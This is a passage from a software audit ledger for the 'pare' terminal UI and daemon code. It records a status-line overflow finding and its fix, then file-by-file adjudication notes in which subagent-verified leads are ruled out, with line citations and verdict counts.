`specs/2026-05-12-pare-v1-design.md:250,253-268`; symptom at `agent_core/workers/types.py:376-378` / `risk_pool.py:384,720`) | Medium |
| X9 | **THE STATUS LINE IS UNBOUNDED AND OVERFLOWS THE TERMINAL, SO A FAILED PANE'S CURSOR IS CUT OFF AT 80 COLUMNS BY AN ORDINARY `ConnectionError` — no attacker and no crafted input required.** `render_for` (`pare/tui/widgets/statusbar.py`) composes `f"{daemon}  {channel}  {panes_text}"` with no width bound of any kind, and `StatusBar` is `height: 1` (`pare/tui/app.py:383-386`). TWO DISTINCT MECHANISMS, both MEASURED in a mounted `run_test` reading `render_lines`: (1) an error containing SPACES fills the row and TRUNCATES at the right edge — at 80 columns, `last_error="ConnectionError: [Errno 111] Connection refused"` paints `...UartPane[FAIL:ConnectionError: [Errno 111] Connection` and `cursor=0` is GONE, while the identical case at 120 columns fits entirely; (2) an error with NO spaces is one unbreakable word, so it WORD-WRAPS to row 1, which `height: 1` never paints — measured with a 4000-character error, row 0 was `'daemon:up  channel:chan-1'` plus blanks and the whole pane summary was absent rather than truncated. `last_error` is `str(exc)` from `Pane._fail` (`pare/tui/panes/base.py:138,:148`), so for `McpConsoleSource` its length is influenced off-host, but mechanism (1) needs no influence at all. **WHAT IS NOT AFFECTED, measured, so this is not read as broader than it is:** `daemon` and `channel` are composed FIRST and ALWAYS survive both mechanisms — an early draft of this row claimed they are pushed off the row and that was wrong. And the `fake` marker is NOT reachable this way: `UartPane[fake cursor=0]` and `UartPane[ok cursor=12]` are short and were measured VISIBLE at both 80 and 120 columns. **LOW, not Medium, and the distinction is the point:** the round-4 markup defect hid pane state in the HEALTHY and FAKE states, which is what made it a safety matter, and this mechanism cannot reach either. Only a failed pane is affected, `FAIL:` itself still shows, and what is lost is the cursor and the tail of the error text. Same family as Q7 (display-only, nothing lost at the source), and rated the same way. **THE CODEBASE ALREADY OWNS THE BOUND AND THIS SINK DOES NOT CALL IT:** `clip_args` (`pare/tui/sanitize.py:45-58`) does per-item and total clipping with `_MAX_ARG`/`_MAX_TOTAL` for the approval modal — the same diagnostic-contrast shape as X6's `for_display`. FIX SHAPE: bound `last_error` (or the composed line) in `render_for`, clipping the ERROR TEXT rather than the line end so the cursor, which is fixed-width and more useful, is never the thing dropped. **FOUND BY SYNTHESIS WHILE WRITING THE ROUND-4 REVIEWER ADJUDICATION, not by the reviewer:** the fix4 brief asked explicitly whether either sink had a LENGTH or LAYOUT attack rather than a byte attack (question 5 of 5) and the reviewer did not answer it; the gap was noticed only when the unanswered question was written down. The reusable part is that a brief's unanswered questions need a checklist, because a reviewer returning a long confident report reads as having covered the brief. Fix phase, round 4 adjudication. **FIXED 2026-11-29 in `507ffcf`.** Both mechanisms were reproduced at 80 columns in a mounted bar reading `render_lines` before the fix, matching this row's quoted output verbatim -- mechanism (1) painted `...[Errno 111] Connection` with `cursor` gone, mechanism (2) painted `daemon:up  channel:chan-1` and nothing else -- and both are closed, measured the same way. **THE FIX SHAPE THIS ROW PRESCRIBES IS RIGHT AND MY FIRST IMPLEMENTATION OF IT WAS WRONG, WHICH IS THE PART WORTH READING.** A FLAT per-error budget satisfied "clip the error text, never the cursor" and kept `cursor=N` on screen -- for a stub pane class called `_P`. The fixed parts of a summary are not fixed across panes: `McpConsoleSource` is fourteen cells longer than the stub, so the same budget pushed the cursor off for the one pane class whose `last_error` actually originates off-host. **My first paint-level verification passed because of the stub's two-character name, which is an artifact of my harness rather than a property of the fix** -- the row's own example uses `UartPane`, and had I used it the flat budget would have failed immediately. The budget therefore applies to the WHOLE summary now, with the cursor-bearing suffix measured and reserved before anything is clipped, and a `_MIN_ERROR_CELLS` floor because an empty `FAIL:` would report a failure and refuse to say what it was. A total line backstop stays for the many-panes case that per-error clipping cannot bound -- verified independently necessary, since removing it produced a 618-cell line. Measured in CELLS for the reason Q7 records. The clip is of the DISPLAY only, which is what makes it legitimate: `Pane._fail` keeps the full string on `last_error` and renders an in-place marker through `on_error`. **WHAT IS NOT CLOSED, stated rather than implied:** at 80 columns with many failed panes the right edge still truncates -- something must be dropped at any width in that case -- and the line is merely bounded now rather than made to fit, because `render_for` is documented as pure text with no DOM lookups and cannot see the terminal. **AN EXISTING CONTROL WAS AMENDED AND SHOULD BE REVIEWED AS ONE:** `test_the_status_line_cannot_carry_a_raw_escape` required the whole conceal payload on screen, which a bounded error clips. It exists to catch a filter that DROPS concealed text rather than revealing it, so it now asserts a prefix of the formerly concealed text plus a clip marker -- both still fail against a `<dropped>` mutant, verified -- and no longer asserts that nothing is clipped, which is this finding's decision to make. | `pare/tui/widgets/statusbar.py` `render_for` + `pare/tui/app.py:383-386` (vs `pare/tui/sanitize.py:45-58`) | Low |

## I — observed live

(none yet)

## Ruled out

One bullet per dispatch task; the per-lead reasons live in the report files
under `docs/audit/qwen/verified/`.

- `pare/agent.py` p1(3)+p2(32)+p3(49) (task 1/5; the subagent over-covered
  into p3:34–49, so 84 leads were verified, not the planned 68): 83 ruled
  out → A1. Highlights (all confirmed by synthesis spot-checks — 5 leads,
  own ranged reads, all hold): both background tasks are tracked and awaited
  in `ashutdown` (`_sweep_task` created :266, cancelled+awaited under
  `suppress(CancelledError)` :355–359; `_pane_activity_task` created :448,
  cancelled+awaited :369–373) — no PAL-A4 fire-and-forget in this file; the
  round loop's single `try:` (:611) runs to `except Exception` (:860) →
  log + ErrorMessage, and every other except logs, re-raises, or converts to
  a user-facing message (no silent swallowing); the `CancelledError` handler
  around `tool_executor.run` (:758–773) settles in-flight tool ids (:772)
  and re-raises (:773); all p3 state writes are event-loop-safe (no
  read-modify-write with an await between read and write; `+=` sites are
  synchronous; `_ensure_pane_activity_worker` check-then-create is a sync
  def, :438/:447–449). p1:2/p1:3: the 5.0 s drain timeout IS caught inside
  `_drain_pane_activity_queue` (:426) — the timeout concern ruled out; the
  distinct unguarded-propagation gap is A1. p2-B:30 (line 266) is a
  `create_task` mislabeled part-B — instance of PAL's p2-B mislabel class
  (judge the quote, not the label). Note: the subagent's RETURN block
  miscounted ("Ruled out: 46" — the report's Ruled-out section covers all 84
  leads). Detail: `docs/audit/qwen/verified/pare_agent.1.verified.md`
  (persisted by synthesis after spot-checks — subagent write denied,
  expected).
- `pare/agent.py` p4(6)+p5:1-46 (task 2/5): 52 ruled out → none. All 6 p4
  external effects are guarded: the prompts read (:391–392) has an
  `exists()` fallback, the pane-activity write (:510) is wrapped in
  `except Exception` → log + failure counter in the worker loop
  (:472–483), and the arcticbase publish (:911–913) sits in a `try:`
  (:910) whose `except (ArcticBaseError, OSError)` (:914) returns a
  reported error string. All 46 p5 leads consistent (40) or cannot_tell
  (6; external spec/operator-design claims); 0 contradicted, so no
  chain-following was needed. Cross-file confirmations: dynamic
  `register_tools()` union with `cls.tools` (agent_core/runtime.py:47–49),
  framework managers populated there (:58–65), env_prefix derivation
  (agent_core/config.py:86–89). p4:1 mislabels a `Path` construction as
  `fs_query` (instance #2 of the p4 kind-mislabel class). Detail:
  `docs/audit/qwen/verified/pare_agent.2.verified.md` (persisted by
  synthesis after spot-checks — subagent write denied, expected).
- `pare/agent.py` p5:47-114 (task 3/5): 68 ruled out → none. consistent=47
  (comment claims match the cited code — setup sentinel :182–193,
  register_tools :220–321, the own-sweep-loop design comments :252–296
  (start_liveness is NEVER called in this file — the only occurrence is
  the :252 comment), _sweep_and_beat skip-beat-on-failed-sweep :298–320,
  ashutdown drain-window comments :360–367), cannot_tell=21 (agent_core
  internals, external spec §8.2/§11, historical/hypothetical claims),
  contradicted=0, so no chain-following was needed. Cross-file confirmations
  (synthesis spot-checks, own ranged reads, all rulings hold): agent_core's
  `_liveness_loop` (manager.py:266–277) is indeed sleep → probe_all →
  log-and-continue with no hook (the :256 comment claim, true but an
  agent_core internal); `probe_all` (manager.py:239–247) skips stdio
  workers because `_probes` returns false for them (manager.py:184–192) —
  "probe_all does nothing for a stdio fleet" is true; `Heartbeat.beat`
  (pare/heartbeat.py:56–88) wraps the whole write in try/except →
  last_error + return False, never raises; `_attach_registries` is
  agent_core/runtime.py:32, called :119. Note: the subagent's RETURN
  miscounted verdicts (48/0/20 vs the mechanically measured 47/0/21);
  measured counts are recorded. Detail:
  `docs/audit/qwen/verified/pare_agent.3.verified.md` (persisted by
  synthesis after spot-checks — subagent write denied, expected).
- `pare/agent.py` p5:115-182 (task 4/5): 68 ruled out → none.
  consistent=64 (comment claims match the cited code — system_prompt join
  :394–400, drain-window/join() semantics :403–436, pane-activity
  worker/persist :439–510, handle_other bounded-queue/DROP :542–555,
  handle_command :557–564, handle_chat setup :595–608, the three
  operator-handback trigger comments :642–658, _settle/_settle_and_handback
  :664–693, the unloaded-worker gate :705–720), cannot_tell=4 (p5:135/136
  external test file + other CaptureRecord producers; p5:154/166
  prompts/system.md text), contradicted=0, so no chain-following was
  needed. Code-verified by synthesis: spin handback fires only via
  `tc.name not in POLL_TOOLS and guard.tripped(...)` (:809); the
  unloaded-worker trigger gates on `tc.name not in self.tool_executor`
  (:719) then `worker_of()` prefix match (:720) — presence in the
  executor is the provenance gate; drops vs write_failures are split
  counters by design (:480 vs :432/:551) and the queue is bounded at
  construction (:120–121). The subagent's RETURN verdict count (64/0/4)
  matched the mechanically measured counts. Detail:
  `docs/audit/qwen/verified/pare_agent.4.verified.md` (persisted by
  synthesis after spot-checks — subagent write denied, expected).
- `pare/agent.py` p5:183-250 (task 5/5): 68 ruled out → none.
  consistent=63 (comment claims match the cited code — the unloaded-worker
  handback return :729–745, the CancelledError settle-then-raise :761–773,
  the raw-result-before-wrapper ordering :774–782, the consecutive
  poll-failure reset :797–800, the artifact-descriptor publish call
  :820–825, the round-failure collection/flush :827–845, the consume-once
  clear :895–899, the reported-never-raised publish tail :914–918),
  cannot_tell=5 (p5:183–186 agent_core's unavailable_reason wording;
  p5:249 external spec §10), contradicted=0, so no chain-following was
  needed. Cross-file confirmations (synthesis spot-checks, own ranged
  reads, all rulings hold): RiskAwareToolPool's `_execute_and_audit`
  (agent_core/workers/risk_pool.py:602) sets `ctx.artifact_descriptor =
  desc` (risk_pool.py:688) — the docstring's landing claim is true, and
  agent_core never clears or publishes the field (its only two
  occurrences are the declaration at agent_core/agent.py:49 and that
  assignment); the :884 `arcticbase_url` feature gate is the SAME
  condition as PublishFinding's registration gate (`if
  self.config.arcticbase_url:` → `extra.append(PublishFinding)`,
  agent.py:231/:235) — p5:236–238 resolved TRUE cross-file. The
  subagent's RETURN verdict count (63/0/5) matched the mechanically
  measured counts; one off-by-one in its own ruling text recorded
  (p5:235: cited ":893 (no descriptor)" — the return is actually :894).
  Detail: `docs/audit/qwen/verified/pare_agent.5.verified.md` (persisted
  by synthesis after spot-checks — subagent write denied, expected).
  **pare/agent.py complete: 340/340 leads adjudicated across tasks 1–5;
  A1 is its only finding.**
- `pare/tui/app.py` p1(7)+p2(26)+p3:1-35 (task 1/4; the subagent overran
  to ALL 55 p3 rows, so 88 leads were verified, not the planned 68): 0
  findings, all 88 ruled out. The subagent's single CONFIRMED — F1, the
  broad `except (asyncio.CancelledError, Exception): pass` awaiting the
  cancelled `_daemon_connect_task` (:684) — was FLIPPED to ruled out by
  synthesis (first synthesis-side flip of this audit): the ENTIRE
  `_spawn_then_connect` body is `except Exception`-guarded (:589–604,
  design comment :585–588: nothing awaits the task on the happy path, so
  escaping exceptions are surfaced via the transcript, not re-raised),
  and its only unguarded trailing call `_refresh_status_bar` (:605) is
  itself guarded (:887–891) — so the only realistic escape is the child
  task's own `CancelledError` from `task.cancel()` (:681), whose swallow
  is REQUIRED (propagating would skip `session.stop()` :688) and which
  skips no cleanup (finally-reap :690–694 runs regardless) — the inverse
  of A1. Everything else: all 7 p1 waits are bounded/caught (the :180
  `timeout=5` caught at :185 — `TimeoutExpired` is a
  `SubprocessError`/`OSError` subclass; the two `asyncio.shield` awaits
  :655/:711 caught, the :712 `pass # nothing is owned` accurate since a
  failed spawn future never records a PID; the :721 `to_thread(reap,
  pid)` caught at :722); all 26 p2 leads ruled out (every p2-A except
  logs, re-raises, sets state + writes transcript, or is an intentional
  `query_one` guard for widgets absent during compose/unmount; the 3
  p2-C tasks are tracked and awaited or `done()`-guarded); all 55 p3
  state writes are event-loop-safe (synchronous; the
  `_live_dirty`/`_live_generation` coalescing at :768–777 is guarded
  against stale renders by the generation check at :784). p2-B:22/23
  (lines 655/711) are `await`s INSIDE `try:` blocks mislabeled
  "un-try'd" — instance #1 of that p2-B sub-flavor. Note: the
  subagent's RETURN miscounted ("Ruled out: 67" vs 88 verified — the
  report's Ruled-out section covers all 88; "Report written: no" is the
  expected write denial). Detail:
  `docs/audit/qwen/verified/pare_tui_app.1.verified.md` (persisted by
  synthesis after spot-checks — subagent write denied, expected).
 - `pare/tui/app.py` p4(12)+p5:1-36(36)=48 (task 2/4): 48 ruled out → none.
   All 12 p4 leads are real external effects that are either guarded or
   pure delegation: the :149 workers.yaml read is `try/except
   (OSError, yaml.YAMLError)`-guarded (:150 → None); the :176 systemctl
   run is `try/except`-guarded (:183–187: FileNotFoundError → False,
   OSError/SubprocessError → log + None; `timeout=5` — TimeoutExpired is a
   SubprocessError subclass); :207/:456/:590/:936 delegate to
   `_systemd_unit_enabled`/`hardware_endpoint`/`resolve_spawn_cwd`/
   `launch_policy`, which own the effects; :77/:109/:112/:142/:146 are
   is_file/env-read probes whose failure falls through to a defined
   default. p5:1–36: consistent=23, cannot_tell=13 (cross-file / external
   claims — agent_core WorkerRegistry, Textual 8.2.8 built-in bindings,
   pare/cli.py, pare/config.py, capture_store/publish_finding/session/
   statusbar, operator/systemd design), contradicted=0 (mechanically
   measured; the subagent's RETURN aggregate 17/19 was a miscount — its
   per-lead labels match the measured 23/13; measured counts canonical).
   p4:647 mislabels a `functools.partial` kwarg line (`spawn_cmd=
   _daemon_command()`, :643–649) as `subprocess` — the spawn happens in
   `detect_or_spawn` imported from pare/tui/daemon_lifecycle.py (app.py:32),
   whose shielded await is guarded at :654–660 — the p4 kind-mislabel
   class again (the subagent mis-attributed the helper to agent_core;
   synthesis corrected the import). Note: the subagent's RETURN miscounted
   verdicts (17/19 vs measured 23/13); its Ruled-out section covers all 48.
   Detail:
   `docs/audit/qwen/verified/pare_tui_app.2.verified.md` (persisted by
   synthesis after spot-checks — subagent write denied, expected).
  - `pare/tui/app.py` p5:37-104 (task 3/4): 68 ruled out → none.
    consistent=48 (comment claims match the cited code — launch_policy's
    three branches :200–212 (systemd enabled → never spawn;
    PARE_TUI_NO_AUTO_SPAWN=1 or unknown systemctl (None) → fail closed;
    otherwise spawn when nothing running), is_sendable :215–219,
    parse_input slash/bare-"/" routing :223–248 (send_command :246 /
    send_chat :248, bare "/" swallowed at :243), the compose shell
    :398–411, BINDINGS ctrl+q explicit entries :259–265, the CSS claims
    :281–335, auto_spawn opt-in :344/:934–944, _record_spawn once-only
    :613–626, on_unmount reap :677–721, _load_theme/watch_theme
    :865–884, the _live_generation bump :753 + stale-render gate :784,
    _build_uart_pane source selection :456–472, _set_pane_daemon_session
    :474–486, on_mount timer :494 + hasattr-not-isinstance connect guard
    :504–506), cannot_tell=20 (cross-file/external — agent_core
    adapters/cli.py:177-183 REPL split, Textual 8.2.8 Footer/binding/
    layout internals, UartPane poll timer / fake wording /
    McpConsoleSource signature, statusbar UART-cursor spec wording,
    tests/test_tui_approval.py _FakeSession, daemon_lifecycle
    detect_or_spawn timeout shape), contradicted=0, so no chain-following
    was needed. Cross-file confirmation (synthesis spot-check, own ranged
    read, ruling holds): p5:104's "detect_or_spawn blocks for up to its
    startup_timeout plus the timeout path's kill waits" (app.py:510–514)
    is TRUE — detect_or_spawn (daemon_lifecycle.py:251) takes
    startup_timeout=5.0 (:256); its timeout path SIGTERMs the group
    (:485) then escalates SIGKILL (:491); reap (:507) likewise. Note: the
    subagent's RETURN verdict count (39/29) was a miscount vs the
    mechanically measured 48/20 (its per-lead labels match the measured
    20 cannot_tell rows exactly) — measured counts canonical (standing
    count rule, third instance). Detail:
    `docs/audit/qwen/verified/pare_tui_app.3.verified.md` (persisted by
    synthesis after spot-checks — subagent write denied, expected).
   - `pare/tui/app.py` p5:105-154 (task 4/4): 50 ruled out → none.
     consistent=36, cannot_tell=14, contradicted=0 (mechanically
     measured; the subagent's RETURN/Notes aggregate 40/10 was a
     miscount — its per-lead labels match the measured 14 cannot_tell
     rows exactly — measured counts canonical, standing count rule,
     fourth instance). All 50 comment claims match the cited code:
     on_mount's background-spawn comment (:510–515, create_task :516),
     _install_sighup_handler's SIGHUP rationale (:524–530),
     _connect's expected-failure comment (:565–568, caught at :564),
     _spawn_then_connect's never-retrieved design comment (:585–588,
     surfaced by except :601), the no-spawn-when-cwd-broken lane
     (:592–597), _record_spawn's idempotency/done-callback docstring
     (:608–616, add_done_callback :652, reap call :716),
     _detect_or_spawn_daemon's transcript-before-thread ordering
     (:631–636) and never-cancelled shielded future (:638–655), the
     attached-line-once-start-connects comment (:673–674, written at
     :579–582), _reap_owned_daemon's mirrored shield (:708–711),
     _write_transcript's commit-first (:731–733), _sync_live_reply's
     coalescing docstring (:757–761, done() guard :769–770),
     _render_live_reply's update-not-append rationale (:779–782,
     update :783), _submit_line's echo-before-send (:804–806, send
     :812) and no-crash-on-dead-connection (:814–819),
     _on_daemon_message's single-dispatch-point docstring (:823–826),
     the disconnect keep-streamed/clean-dedup comment (:831–833),
     the stale-spawn-failure clear (:838–840),
     action_cycle_layout's 4-state cycle (:852, modulo :857),
     watch_theme's persist guard (:879–884),
     handle_tool_approval_request's non-blocking push_screen
     (:902–909, :910), and _send_approval_response's guarded
     single-send-path (:913–931, send :928). Cross-file confirmations
     (synthesis spot-checks, own ranged reads, all rulings hold):
     p5:142/143 — agent_core/client.py:53 is exactly `assert
     self.writer is not None, "connect() before send()"`; p5:147/148
     — end_turn (pare/tui/widgets/transcript.py:105–111) "Close the
     turn without a terminator (the connection dropped): commit the
     in-progress text and reset the dedup state"; p5:151 —
     LAYOUT_CLASSES (app.py:59) is the 4-state tuple the docstring
     cycles. Note: two subagent reason-text blemishes (rulings held,
     persisted text corrected): p5:106's reason mislabeled the claim
     as "SIGHUP" (it is the unready-app claim; p5:110 is the SIGHUP
     one) and p5:137's reason called the done() coalescing guard
     (:769–770) a "generation guard" (the generation check is :784).
     Detail:
     `docs/audit/qwen/verified/pare_tui_app.4.verified.md` (persisted
     by synthesis after spot-checks — subagent write denied, expected).
     **pare/tui/app.py complete: 254/254 leads adjudicated across
     tasks 1–4 (88 + 48 + 68 + 50); zero findings.**
 - `pare/tui/panes/uart.py` p1(3)+p2(12)+p3(21)=36 (task 1/4 of 4 — the
   split was defined on the checklist line this dispatch: p5's 169 claims
   cannot fit two ≤~70 chunks once p1+p2+p3 take the first slot, so
   4 tasks: 36 / p4(3)+p5:1-56=59 / p5:57-113=57 / p5:114-169=56):
   35 ruled out → A2. All 3 p1 leads are constants/constructor defaults,
   not live waits (DEFAULT_UART_POLL_INTERVAL=0.05 :46 carries its
   measured-RTT spec-§6.2-floor rationale :41–45; the actual polling is a
   bounded Textual set_interval timer — the base pane is the separate
   pare/tui/panes/base.py dispatch). Every except + else in the file has a
   consequence: the NoMatches at :187/:334 are expected pre-mount guards
   (child not yet composed → return); :238 routes to `_fail(exc)`
   (healthy=False + last_error + on_error); :390 captures the send error
   into `error` for the :395 marker (the unguarded finally-await on the
   same construct is A2); :468 → logger.exception + first-of-streak marker
   (:476–478) with the :479 else resetting the flag on success. All p2-B
   awaits are plain awaited calls in their own coroutine (:202, :248,
   :439, :467); p2:B:10 (:393) is the p2-B sub-flavor mislabel again — the
   await sits inside a try/finally, and its unguardedness is filed as A2.
   All 21 p3 writes are constructor-only assignments in the sync `__init__`
   (:100–157) or synchronous single-event-loop writes with no await between
   read and write (:288, :331, :417–426, :434/:440–442, :478/:480).
   Cross-file (synthesis spot-checks, own ranged reads, all rulings hold):
   PaneActivityMessage is a plain @dataclass (pare/protocol.py:13–33, no
   validation, no `__post_init__`) so its construction cannot raise;
   Pane.send (pare/tui/panes/base.py:213–218) raises RuntimeError for
   no-session/no-input else delegates to source.send. The subagent's
   RETURN counts (1 confirmed + 35 ruled out = 36) matched. Detail:
   `docs/audit/qwen/verified/pare_tui_panes_uart.1.verified.md` (persisted
   by synthesis after spot-checks — subagent write denied, expected).
 - `pare/tui/panes/uart.py` p4(3)+p5:1-56=59 (task 2/4): 59 ruled out →
   none. All 3 p4 leads are real external effects but all guarded:
   :237 `source.read()` is inside `try/except Exception` :236–240 →
   `_fail(exc)`; :389 `super().send(data)` (the UART device write) is
   guarded by `except` :390–391 capturing into `error` for the :395
   marker (the unguarded finally-await at :393 on the same construct is
   A2, already filed); :467 `_daemon_session.send(msg)` (the activity
   log) is guarded by `try/except` :466–478 → `logger.exception` +
   first-of-streak marker :476–478, with the :479 else resetting the
   flag on success. p5 (56) measured consistent=40 / cannot_tell=16 /
   contradicted=0, and the subagent's RETURN matched. The 16
   cannot_tell are all cross-file: ConsoleSlice honesty fields
   (pare/tui/sources/base.py :7–8), the security boundary (:80), other
   panes' can_send (:93), workers.yaml (:97), Task 9 callers (:126),
   `DaemonSession._read_loop` (:132), the app's
   `_set_pane_daemon_session(None)` (:133), the base connect-retry
   (:146), Tab stops (:163), PaneDock focus-cycling (:171–172),
   Textual MRO dispatch (:177–178), on_mount double-attach (:180–181).
   p4 kind-mislabel instance #3 (all 3 leads kind `db` — an MCP read,
   a device write, a daemon-session send; judged on the quote, not the
   kind). Note: two subagent reason-text blemishes (rulings held,
   persisted text corrected): the `_log_send_failure_marked` set is at
   :478 (subagent cited :477, the `_mark` line) and p5:25 says "in
   render()" but the pane has no `render()` method (the styling is in
   `_append` :331–340; substance correct). The rejects file has 6
   quote_mismatch rows (multi-line docstring quotes rejected by the
   single-line gate at source lines 15, 75, 76, 136, 214, 318) — not
   in the jsonl, not affected. Detail:
   `docs/audit/qwen/verified/pare_tui_panes_uart.2.verified.md`
   (persisted by synthesis after spot-checks — subagent write denied,
   expected).
 - `pare/tui/panes/uart.py` p5:57-113=57 (task 3/4, citing source
   lines 207–346): 57 ruled out → none. No p4 leads in this task. p5
   measured consistent=43 / cannot_tell=14 / contradicted=0; the
   subagent's RETURN (40/15) was a miscount — measured counts
   recorded. 6 cross-file claim groups resolved TRUE by synthesis
   spot-checks (own ranged reads, all rulings hold): base.py assigns
   `self.session` only at :108 (initial attach) and :191
   (`_retry_attach`), both `= await self.attach()` — the "one place
   the session can be set" claim (:210, also the :214 rejects row) is
   true; base.py:129 `source.read(self.cursor)` takes no limit, so
   without the override `read_limit` would be dead (:229–231);
   base.py:157–163 `_succeed` is a sync def ending in the plain (not
   awaited) `self.on_slice(slice_)` (:163); the ConsoleSlice docstring
   (pare/tui/sources/base.py:48–53) defines remaining/limit_applied
   as the :275–279 claim states; the base retries attach on its own
   backoff timer (`_poll_tick` → `_retry_attach` → `_fail_attach` →
   `_backoff` → `_reschedule`, base.py:165–197 — the :297 claim); the
   installed mcp client SDK (mcp/client/streamable_http.py:372–374)
   maps HTTP 404 to `ErrorData(code=32600, message="Session
   terminated")` (:534–540 — the :299–300 claim; resolves the
   subagent's Unverifiable flag). Still cannot_tell after
   chain-following: p5:105/106 (Textual's `is_mounted` during
   on_mount + RichLog write deferral — framework internals) and
   p5:108 (unmounted test panes' children — test-file claim); the
   in-file substance (the NoMatches guard :332–335) is consistent.
   Rejects file: 6 quote_mismatch rows (source lines 15, 75, 76,
   136, 214, 318) — not in the jsonl, not affected; the :214 row is
   the same claim family as p5:59/p5:62 (resolved TRUE above) and the
   :318 row as p5:99. A2 and the adjudicated p4 guards were NOT
   re-filed. Detail:
   `docs/audit/qwen/verified/pare_tui_panes_uart.3.verified.md`
   (persisted by synthesis after spot-checks — subagent write denied,
   expected).
 - `pare/tui/panes/uart.py` p5:114-169=56 (task 4/4, citing source
   lines 347–487): 56 ruled out → none. No p4 leads in this task. p5
   measured consistent=47 / cannot_tell=9 / contradicted=0 — the
   subagent's RETURN (47/0/9) matched the measured counts (no
   miscount, standing count rule). Cross-file resolution (synthesis
   spot-checks, own ranged reads, all rulings hold): p5:161 —
   "`_flush_observed` from a Textual timer" (source :471) is TRUE:
   `advance` (uart.py:248, under the :247 gate) is the ONLY caller of
   `_flush_observed` (grep: single occurrence), driven by the base
   timer — `self.set_interval(interval, self._poll_tick)`
   (base.py:176) → `_poll_tick` → `await self.advance()`
   (base.py:182) — resolving the subagent's cannot_tell flag (the
   timer mechanism was already established context from tasks 1/4 +
   3/4). The 8 remaining cannot_tell are genuine cross-file/spec:
   p5:118 (spec S3.3), p5:121–125 (risk-pool architecture /
   workers.yaml:113–118 / spec S3.2), p5:159/160 (daemon-crash →
   DaemonDisconnected window — app/session/daemon timing). A2 (BOTH
   regions — submit :386–395 and _log_activity :444–481 — sit INSIDE
   this task's source range) and the adjudicated p4 guards
   (:236–240, :390–391, :466–478) were NOT re-filed. Detail:
   `docs/audit/qwen/verified/pare_tui_panes_uart.4.verified.md`
   (written by the subagent itself — the write tool was NOT denied,
   first non-denied write of the audit; spot-checked).
   **pare/tui/panes/uart.py complete: 208/208 leads adjudicated across
   tasks 1–4 (36 + 59 + 57 + 56); A2 its only finding.**
 - 2026-11-18 dispatch 14/52 (1 of 2) — pare/tui/daemon_lifecycle.py,
   task 1 = p1(13)+p2(34)+p3(5)+p4(14) = 66 leads
   (`p1_timeouts_waits` / `p2_exceptions_tasks` / `p3_state_writes` /
   `p4_external_effects` files): 0 confirmed, 66 ruled out. Highlights:
   the module is pure-stdlib blocking code (no asyncio, zero awaits) run
   on a worker thread (app.py:641 `run_in_executor`), so all 34 p2 leads
   are part-A; the four deadline loops — `_wait_for_starting_daemon`
   :157–172, `_wait_for_concurrent_spawn` :340–346, the `_spawn_locked`
   readiness poll :451–470, `_wait_exited` :499–505 — are all bounded by
   `time.monotonic() + timeout` parameters (`startup_timeout` default 5.0,
   :256), and `_terminate_child` is a linear TERM→KILL escalation
   (:485→:491) whose two `child.wait` calls (:487, :493) each catch
   `subprocess.TimeoutExpired` (2.0s waits, :71–72) — no unbounded wait
   path exists. All five `_owned` access sites (:438–439, :461–462,
   :474–475, :522–523, :538–539) sit under `with _owned_lock:`
   (`threading.Lock`, :82); `reap` takes the Popen reference under the
   lock, then signals/waits on the object outside it; the "abandoned"
   reap result deliberately stays in `_owned` (:535). The stale-socket
   unlink (:381) requires the held spawn lock + a fresh connect refusal +
   `_not_a_socket` False (:373) + `_bound_in_kernel is False`
   (:375–376); the temp-log unlink on spawn failure (:430) is guarded at
   :431–432. `_signal_group` signals the process group only after
   `pgid == pid and pgid != os.getpgrp()` (:187–198), falling back to
   `kill(pid)` otherwise — never the TUI's own group. The app.py p5:104
   timeout-shape claim (dispatch 8 task 3) re-verifies TRUE against
   :256/:485–491/:508. Subagent RETURN 0 findings / 66 ruled out matched
   the mechanical quote check (0/66 mismatches); write tool denied,
   report persisted by synthesis after spot-checks:
   `docs/audit/qwen/verified/pare_tui_daemon_lifecycle.1.verified.md`.
 - 2026-11-19 dispatch 14/52 (2 of 2) — pare/tui/daemon_lifecycle.py,
   task 2 = p5(76) leads (`p5_claims` file): 0 confirmed, 75 ruled out.
   p5 verdicts (measured mechanically over the input lines, canonical):
   70 consistent / 6 cannot_tell / 0 contradicted; the 6 cannot_tell
   (p5:35/39/51/62/65/66) are OS/system-level behaviors, none contradicting
   the file. p5:65's close_fds-default claim resolved TRUE by synthesis
   (venv Python 3.12.3 `Popen.__init__` signature shows an explicit
   close_fds=True default; :415–421 does not set it; `_default_spawn`
   :186 passes `**popen_kwargs`). The subagent's F1 (the p5:65 "close_fds
   not explicit" doc gap, [W][Low]) was FLIPPED to ruled out by synthesis
   — speculative future drift, no docs-vs-code drift today: second
   synthesis-side flip of this audit (first: app.py :684). The subagent's
   RETURN verdict counts (72/4/0) mismatch the measured input (70/6/0) —
   it re-classified p5:51 and p5:65; miscount recorded (6th instance).
   Mechanical quote check 0/76; write tool denied, report persisted by
   synthesis after spot-checks:
   `docs/audit/qwen/verified/pare_tui_daemon_lifecycle.2.verified.md`.
   **pare/tui/daemon_lifecycle.py complete: 142/142 leads adjudicated
   across tasks 1–2 (66 + 76); zero findings.**
 - 2026-11-19 dispatch 15/52 (1 of 2) — scripts/smoke_worker_commands.py,
   task 1 = p1(8)+p2(23) = 31 leads: 1 confirmed (Q1 — the file's only
   finding and the first Q-category finding of the audit), 30 ruled out.
   Highlights: the module is an asyncio smoke EXECUTION (docstring
   "Not a test — an execution") — main() :213–253 spawns the REAL
   pare-daemon via Popen :218 with stdout/stderr → a temp log
   :216–217, `asyncio.run(wait_for_socket)` :226 (15 s bounded, :39) and
   `asyncio.run(run_checks)` :228 (8 numbered wire sections over
   agent_core's DaemonConnection), and a guaranteed SIGTERM→SIGKILL
   termination in `finally` :232–250. Q1 [Q][Low]: the post-SIGKILL
   `proc.wait(timeout=5)` :240 sits in the `finally` inside the
   `except TimeoutExpired` handler :238 with no nested try — a
   TimeoutExpired there propagates out of main, skipping the log close
   :241, the daemon-log print :242–246, and `os.remove` :248 (temp log
   leaks + lost output in the exact run where the daemon misbehaved);
   rare trigger (child not exiting 5 s post-SIGKILL); in-repo asymmetry:
   daemon_lifecycle.py:492–495 swallows the identical error. All other
   waits bounded (deadline loop :60, 20×0.1 s probe :66–73, wait 10 s
   :237 with escalation :238); all 16 p2-B leads the
   mislabeled-plain-await sub-flavor (zero create_task in the file);
   p2-C:218 Popen result checked via poll/signal/wait :234–240.
   Synthesis observation (not a lead, no finding): the probe
   early-return :74 can only cause a FALSE NEGATIVE (the real gate is
   run_checks' own `conn.connect()` :82 → loud via :229) — no spurious
   pass possible. Subagent RETURN miscounted the p2 split (7th recorded
   miscount). Report written by the subagent (second non-denied write),
